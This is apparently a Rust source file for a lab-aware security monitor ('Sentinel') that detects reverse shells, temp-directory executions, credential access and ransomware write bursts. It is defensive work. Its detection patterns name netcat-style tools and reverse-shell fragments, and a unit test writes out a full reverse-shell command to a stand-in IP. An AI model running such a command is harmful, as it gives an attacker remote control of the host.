//! Lab-Aware Process, Network & Anti-Ransomware Anomaly Detector (`Sentinel`)
//! (`LiraiOS-Plan.md` Section 3, 4.3, Step 2).
//!
//! Design Highlights:
//! - Strictly **Lab-Aware**: recognizes authorized SecLab tools and container traffic
//!   inside `seclab_scope.json` without false alarms when `SecLabStandard` or
//!   `SecLabNetAudit` is active.
//! - Immediately fires **Critical** [`SecurityEvent`] alerts on:
//!   1. SecLab container traffic targeting an IP outside `seclab_scope.json`
//!   2. Host-side reverse shells, suspicious `/tmp` executions, or credential harvesting
//!   3. Ransomware burst file writes or any tamper attempt against `/.lirai_snapshots`

use std::collections::{HashMap, VecDeque};
use std::net::Ipv4Addr;
use std::sync::Mutex;

use chrono::Utc;
use lirai_proto::{
    SecLabMode, SecLabScope, SecurityEvent, SecuritySeverity, DEFAULT_SNAPSHOTS_DIR,
};
use uuid::Uuid;

use crate::firewall::CompiledSecLabScope;
use crate::guard::current_unix_ms;
use crate::taint::{detect_sensitive_path, normalize_path_lexical};

/// Maximum historical [`SecurityEvent`] entries retained in memory.
const MAX_RETAINED_EVENTS: usize = 512;

/// Rolling time window (ms) for detecting ransomware burst writes.
const RANSOMWARE_BURST_WINDOW_MS: u64 = 2_000;

/// Number of rapid distinct file mutations by a single PID within the window that triggers alert.
const RANSOMWARE_BURST_THRESHOLD: usize = 15;

/// Number of suspicious encryption-extension writes within the window that triggers immediate alert.
const RANSOMWARE_EXT_THRESHOLD: usize = 5;

/// Authorized security research tools allowed *inside* the SecLab container when SecLab is active.
const AUTHORIZED_SECLAB_TOOLS: &[&str] = &[
    "nmap",
    "masscan",
    "burpsuite",
    "ghidra",
    "aircrack-ng",
    "airodump-ng",
    "aireplay-ng",
    "wireshark",
    "tshark",
    "tcpdump",
    "sqlmap",
    "gobuster",
    "ffuf",
    "feroxbuster",
    "nikto",
    "hydra",
    "john",
    "hashcat",
    "msfconsole",
    "metasploit",
    "responder",
    "impacket",
    "radare2",
    "gdb",
];

/// Ransomware-associated encrypted file extensions.
const RANSOMWARE_EXTENSIONS: &[&str] = &[
    ".locked",
    ".enc",
    ".encrypted",
    ".crypt",
    ".crypted",
    ".ransom",
    ".wcry",
    ".lockbit",
    ".blackcat",
];

/// Observed process execution telemetry fed into [`Sentinel`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProcessActivity {
    pub pid: u32,
    pub binary_name: String,
    pub exe_path: String,
    pub cmdline: String,
    pub cgroup_id: Option<u32>,
    pub in_seclab_container: bool,
}

/// Observed outbound network connection telemetry fed into [`Sentinel`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct NetworkActivity {
    pub pid: u32,
    pub process_name: String,
    pub dst_ip: Ipv4Addr,
    pub dst_port: u16,
    pub cgroup_id: Option<u32>,
    pub in_seclab_container: bool,
}

/// Observed filesystem write/rename activity fed into [`Sentinel`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct FileWriteActivity {
    pub pid: u32,
    pub process_name: String,
    pub target_path: String,
    pub timestamp_ms: u64,
}

#[derive(Debug, Clone)]
struct WriteRecord {
    timestamp_ms: u64,
    is_ransom_ext: bool,
}

#[derive(Debug)]
struct SentinelState {
    mode: SecLabMode,
    scope: CompiledSecLabScope,
    events: VecDeque<SecurityEvent>,
    pid_writes: HashMap<u32, VecDeque<WriteRecord>>,
}

/// Lab-Aware Sentinel daemon component generating structured [`SecurityEvent`] records.
pub struct Sentinel {
    state: Mutex<SentinelState>,
}

impl std::fmt::Debug for Sentinel {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let count = self.state.lock().map(|s| s.events.len()).unwrap_or(0);
        f.debug_struct("Sentinel")
            .field("event_count", &count)
            .finish_non_exhaustive()
    }
}

impl Default for Sentinel {
    fn default() -> Self {
        Self::new(SecLabMode::Daily, SecLabScope::default())
    }
}

impl Sentinel {
    /// Creates a new [`Sentinel`] initialized with the active security profile and SecLab scope.
    #[must_use]
    pub fn new(mode: SecLabMode, scope: SecLabScope) -> Self {
        let compiled = CompiledSecLabScope::compile(&scope)
            .unwrap_or_else(|_| CompiledSecLabScope::compile(&SecLabScope::default()).expect("default scope valid"));
        Self {
            state: Mutex::new(SentinelState {
                mode,
                scope: compiled,
                events: VecDeque::new(),
                pid_writes: HashMap::new(),
            }),
        }
    }

    /// Synchronizes Sentinel's Lab-Aware context whenever SecLab switches mode or scope.
    pub fn update_seclab_context(&self, mode: SecLabMode, scope: &SecLabScope) {
        let mut st = self.state.lock().expect("sentinel mutex poisoned");
        st.mode = mode;
        if let Ok(compiled) = CompiledSecLabScope::compile(scope) {
            st.scope = compiled;
        }
    }

    /// Evaluates an outbound network connection.
    ///
    /// - Authorized SecLab container traffic targeting an IP within `seclab_scope.json`
    ///   produces **no false alarm** (`None`).
    /// - SecLab container traffic targeting an IP outside `seclab_scope.json` triggers an
    ///   immediate `Critical` alert.
    /// - Suspicious host-side outbound connections (outside SecLab) trigger `Critical`/`High` alerts.
    pub fn inspect_network(&self, net: &NetworkActivity) -> Option<SecurityEvent> {
        let mut st = self.state.lock().expect("sentinel mutex poisoned");
        let is_seclab_active = st.mode != SecLabMode::Daily;
        let is_seclab_proc =
            net.in_seclab_container || net.cgroup_id == Some(st.scope.cgroup_id_u32);

        if is_seclab_proc {
            if is_seclab_active && st.scope.is_authorized_ip(net.dst_ip) {
                // Strictly Lab-Aware: authorized container traffic inside scope -> no alarm!
                return None;
            }
            let event = build_event(
                SecuritySeverity::Critical,
                "sentinel.seclab_scope",
                format!(
                    "SecLab process '{}' (pid={}) attempted out-of-scope connection to {}:{} \
                     outside authorized CIDRs {:?}",
                    net.process_name,
                    net.pid,
                    net.dst_ip,
                    net.dst_port,
                    st.scope.raw.authorized_cidrs
                ),
                "nftables_drop_and_alert",
            );
            push_event(&mut st.events, event.clone());
            return Some(event);
        }

        // Host-side process check (never exempted even while SecLab is active).
        let proc_lower = net.process_name.to_ascii_lowercase();
        let is_suspicious_host_net = matches!(
            proc_lower.as_str(),
            "nc" | "ncat" | "netcat" | "socat" | "xmrig" | "minerd" | "msfconsole"
        ) || is_known_c2_port(net.dst_port);

        if is_suspicious_host_net && !net.dst_ip.is_loopback() {
            let event = build_event(
                SecuritySeverity::Critical,
                "sentinel.host_network",
                format!(
                    "Host process '{}' (pid={}) initiated suspicious outbound connection to {}:{}",
                    net.process_name, net.pid, net.dst_ip, net.dst_port
                ),
                "alert_and_recommend_block",
            );
            push_event(&mut st.events, event.clone());
            return Some(event);
        }

        None
    }

    /// Evaluates a newly observed or active process execution.
    pub fn inspect_process(&self, proc_act: &ProcessActivity) -> Option<SecurityEvent> {
        let mut st = self.state.lock().expect("sentinel mutex poisoned");
        let is_seclab_active = st.mode != SecLabMode::Daily;
        let is_seclab_proc =
            proc_act.in_seclab_container || proc_act.cgroup_id == Some(st.scope.cgroup_id_u32);
        let bin_lower = proc_act.binary_name.to_ascii_lowercase();

        // Authorized SecLab pentest binaries running INSIDE the SecLab container when SecLab is active.
        if is_seclab_active
            && is_seclab_proc
            && AUTHORIZED_SECLAB_TOOLS.contains(&bin_lower.as_str())
        {
            return None;
        }

        let cmd_lower = proc_act.cmdline.to_ascii_lowercase();

        // 1. Reverse shell & remote-code-execution pipe patterns on the host.
        if !is_seclab_proc && looks_like_reverse_shell(&cmd_lower) {
            let event = build_event(
                SecuritySeverity::Critical,
                "sentinel.host_process",
                format!(
                    "Detected host reverse-shell / remote payload execution by '{}' (pid={}): {}",
                    proc_act.binary_name, proc_act.pid, proc_act.cmdline
                ),
                "quarantine_process_and_alert",
            );
            push_event(&mut st.events, event.clone());
            return Some(event);
        }

        // 2. Host binary executing from volatile temp/shared memory directories.
        let norm_exe = normalize_path_lexical(&proc_act.exe_path).to_ascii_lowercase();
        if !is_seclab_proc
            && (norm_exe.starts_with("/tmp/")
                || norm_exe.starts_with("/dev/shm/")
                || norm_exe.starts_with("/var/tmp/"))
        {
            let event = build_event(
                SecuritySeverity::High,
                "sentinel.host_process",
                format!(
                    "Untrusted host executable launched from volatile directory '{}' (pid={})",
                    proc_act.exe_path, proc_act.pid
                ),
                "alert_and_audit",
            );
            push_event(&mut st.events, event.clone());
            return Some(event);
        }

        // 3. Unauthorized host credential harvesting via CLI arguments.
        if !is_seclab_proc {
            for token in proc_act.cmdline.split_whitespace() {
                if let Some(matched) = detect_sensitive_path(token) {
                    if !matches!(
                        bin_lower.as_str(),
                        "ssh" | "ssh-agent" | "gpg" | "gpg-agent" | "sshd" | "lirai-privileged"
                    ) {
                        let event = build_event(
                            SecuritySeverity::Critical,
                            "sentinel.credential_guard",
                            format!(
                                "Host process '{}' (pid={}) accessed sensitive credential path '{}' ({matched})",
                                proc_act.binary_name, proc_act.pid, token
                            ),
                            "alert_and_audit",
                        );
                        push_event(&mut st.events, event.clone());
                        return Some(event);
                    }
                }
            }
        }

        None
    }

    /// Evaluates filesystem write activity for ransomware burst encryption or snapshot tampering.
    pub fn inspect_file_write(&self, write: &FileWriteActivity) -> Option<SecurityEvent> {
        let mut st = self.state.lock().expect("sentinel mutex poisoned");
        let norm_target = normalize_path_lexical(&write.target_path).to_ascii_lowercase();
        let snaps_root = normalize_path_lexical(DEFAULT_SNAPSHOTS_DIR).to_ascii_lowercase();

        // Immediate Critical alert if any process attempts to modify read-only snapshots!
        if norm_target == snaps_root
            || norm_target.starts_with(&format!("{snaps_root}/"))
            || norm_target.contains("/.lirai_snapshots/")
        {
            let event = build_event(
                SecuritySeverity::Critical,
                "sentinel.ransomware",
                format!(
                    "Process '{}' (pid={}) attempted unauthorized write to read-only snapshot storage '{}'",
                    write.process_name, write.pid, write.target_path
                ),
                "blocked_ro_snapshot_and_freeze_pid",
            );
            push_event(&mut st.events, event.clone());
            return Some(event);
        }

        let is_ransom_ext = RANSOMWARE_EXTENSIONS
            .iter()
            .any(|ext| norm_target.ends_with(ext));

        let now = if write.timestamp_ms == 0 {
            current_unix_ms()
        } else {
            write.timestamp_ms
        };
        let window_start = now.saturating_sub(RANSOMWARE_BURST_WINDOW_MS);

        let history = st.pid_writes.entry(write.pid).or_default();
        history.push_back(WriteRecord {
            timestamp_ms: now,
            is_ransom_ext,
        });
        while let Some(front) = history.front() {
            if front.timestamp_ms < window_start {
                history.pop_front();
            } else {
                break;
            }
        }

        let total_burst = history.len();
        let ransom_ext_count = history.iter().filter(|r| r.is_ransom_ext).count();

        if total_burst >= RANSOMWARE_BURST_THRESHOLD
            || ransom_ext_count >= RANSOMWARE_EXT_THRESHOLD
        {
            // Clear window after firing to avoid duplicating identical burst alerts per subsequent write.
            history.clear();
            let event = build_event(
                SecuritySeverity::Critical,
                "sentinel.ransomware",
                format!(
                    "Ransomware burst write anomaly by '{}' (pid={}): {} rapid mutations ({} encrypted extensions) within {} ms; latest target '{}'",
                    write.process_name,
                    write.pid,
                    total_burst,
                    ransom_ext_count,
                    RANSOMWARE_BURST_WINDOW_MS,
                    write.target_path
                ),
                "freeze_pid_sigstop_and_alert",
            );
            push_event(&mut st.events, event.clone());
            return Some(event);
        }

        None
    }

    /// Manually records an externally detected [`SecurityEvent`] (e.g. from PolicyGuard or Firewall).
    pub fn record_event(&self, event: SecurityEvent) {
        let mut st = self.state.lock().expect("sentinel mutex poisoned");
        push_event(&mut st.events, event);
    }

    /// Returns up to `limit` most recent [`SecurityEvent`]s (newest first).
    #[must_use]
    pub fn recent_events(&self, limit: u32) -> Vec<SecurityEvent> {
        let st = self.state.lock().expect("sentinel mutex poisoned");
        let max = if limit == 0 {
            st.events.len()
        } else {
            usize::try_from(limit).unwrap_or(usize::MAX)
        };
        st.events.iter().rev().take(max).cloned().collect()
    }

    /// Scans live Linux `/proc/<pid>` entries to detect anomalous host processes.
    #[cfg(target_os = "linux")]
    pub fn scan_linux_proc(&self) -> Vec<SecurityEvent> {
        let mut alerts = Vec::new();
        let Ok(entries) = std::fs::read_dir("/proc") else {
            return alerts;
        };

        for entry in entries.flatten() {
            let fname = entry.file_name();
            let Some(pid_str) = fname.to_str() else {
                continue;
            };
            let Ok(pid) = pid_str.parse::<u32>() else {
                continue;
            };

            let base = entry.path();
            let binary_name = std::fs::read_to_string(base.join("comm"))
                .unwrap_or_default()
                .trim()
                .to_string();
            let exe_path = std::fs::read_link(base.join("exe"))
                .map(|p| p.to_string_lossy().into_owned())
                .unwrap_or_default();
            let cmdline_raw = std::fs::read(base.join("cmdline")).unwrap_or_default();
            let cmdline = cmdline_raw
                .split(|&b| b == 0)
                .filter(|s| !s.is_empty())
                .map(|s| String::from_utf8_lossy(s))
                .collect::<Vec<_>>()
                .join(" ");
            let cgroup_text = std::fs::read_to_string(base.join("cgroup")).unwrap_or_default();
            let in_seclab_container = cgroup_text.contains("lirai-seclab");

            if let Some(ev) = self.inspect_process(&ProcessActivity {
                pid,
                binary_name,
                exe_path,
                cmdline,
                cgroup_id: None,
                in_seclab_container,
            }) {
                alerts.push(ev);
            }
        }
        alerts
    }
}

fn build_event(
    severity: SecuritySeverity,
    source: &str,
    description: String,
    action_taken: &str,
) -> SecurityEvent {
    SecurityEvent {
        id: format!("sec_{}", Uuid::new_v4().simple()),
        severity,
        source: source.to_string(),
        description,
        action_taken: action_taken.to_string(),
        created_at: Utc::now().to_rfc3339(),
    }
}

fn push_event(events: &mut VecDeque<SecurityEvent>, event: SecurityEvent) {
    if events.len() >= MAX_RETAINED_EVENTS {
        events.pop_front();
    }
    events.push_back(event);
}

fn looks_like_reverse_shell(cmd_lower: &str) -> bool {
    cmd_lower.contains("/dev/tcp/")
        || cmd_lower.contains("bash -i")
        || cmd_lower.contains("sh -i")
        || cmd_lower.contains("nc -e ")
        || cmd_lower.contains("ncat -e ")
        || cmd_lower.contains("mkfifo /tmp/")
        || ((cmd_lower.contains("curl ") || cmd_lower.contains("wget "))
            && (cmd_lower.contains("| sh") || cmd_lower.contains("| bash")))
}

fn is_known_c2_port(port: u16) -> bool {
    matches!(port, 4444 | 1337 | 31337 | 6667)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lab_aware_ignores_authorized_seclab_traffic_and_alerts_on_scope_breach() {
        let sentinel = Sentinel::new(SecLabMode::SecLabStandard, SecLabScope::default());

        // 1. Authorized nmap inside SecLab container targeting 10.10.5.20 -> NO false alarm!
        assert!(sentinel
            .inspect_process(&ProcessActivity {
                pid: 2001,
                binary_name: "nmap".into(),
                exe_path: "/usr/bin/nmap".into(),
                cmdline: "nmap -sV 10.10.5.20".into(),
                cgroup_id: Some(0x0010_0001),
                in_seclab_container: true,
            })
            .is_none());

        assert!(sentinel
            .inspect_network(&NetworkActivity {
                pid: 2001,
                process_name: "nmap".into(),
                dst_ip: Ipv4Addr::new(10, 10, 5, 20),
                dst_port: 443,
                cgroup_id: Some(0x0010_0001),
                in_seclab_container: true,
            })
            .is_none());

        // 2. Out-of-scope IP from SecLab container -> immediate Critical alert!
        let breach = sentinel
            .inspect_network(&NetworkActivity {
                pid: 2001,
                process_name: "nmap".into(),
                dst_ip: Ipv4Addr::new(1, 1, 1, 1),
                dst_port: 80,
                cgroup_id: Some(0x0010_0001),
                in_seclab_container: true,
            })
            .expect("out-of-scope SecLab traffic must trigger Critical alert");
        assert_eq!(breach.severity, SecuritySeverity::Critical);
        assert_eq!(breach.source, "sentinel.seclab_scope");

        // 3. Host-side reverse shell triggers Critical alert even while SecLab is active!
        let revshell = sentinel
            .inspect_process(&ProcessActivity {
                pid: 3333,
                binary_name: "bash".into(),
                exe_path: "/usr/bin/bash".into(),
                cmdline: "bash -i >& /dev/tcp/198.51.100.9/4444 0>&1".into(),
                cgroup_id: Some(0),
                in_seclab_container: false,
            })
            .expect("host reverse shell must trigger Critical alert");
        assert_eq!(revshell.severity, SecuritySeverity::Critical);
    }

    #[test]
    fn ransomware_burst_writes_and_snapshot_tamper_trigger_critical_alerts() {
        let sentinel = Sentinel::default();

        // Snapshot tamper attempt -> immediate Critical alert.
        let snap_tamper = sentinel
            .inspect_file_write(&FileWriteActivity {
                pid: 9001,
                process_name: "cryptor".into(),
                target_path: "/.lirai_snapshots/tx_abc/alice/doc.txt".into(),
                timestamp_ms: 10_000,
            })
            .expect("snapshot tamper must alert immediately");
        assert_eq!(snap_tamper.severity, SecuritySeverity::Critical);

        // Rapid encrypted burst writes -> Critical alert on 5th .locked file!
        let mut fired = None;
        for i in 0..6 {
            fired = sentinel.inspect_file_write(&FileWriteActivity {
                pid: 9002,
                process_name: "evil_locker".into(),
                target_path: format!("/home/alice/Documents/file_{i}.docx.locked"),
                timestamp_ms: 20_000 + i * 50,
            });
            if fired.is_some() {
                break;
            }
        }
        let alert = fired.expect("ransomware burst must trigger Critical alert");
        assert_eq!(alert.severity, SecuritySeverity::Critical);
        assert_eq!(alert.source, "sentinel.ransomware");
        assert!(sentinel.recent_events(10).len() >= 2);
    }
}
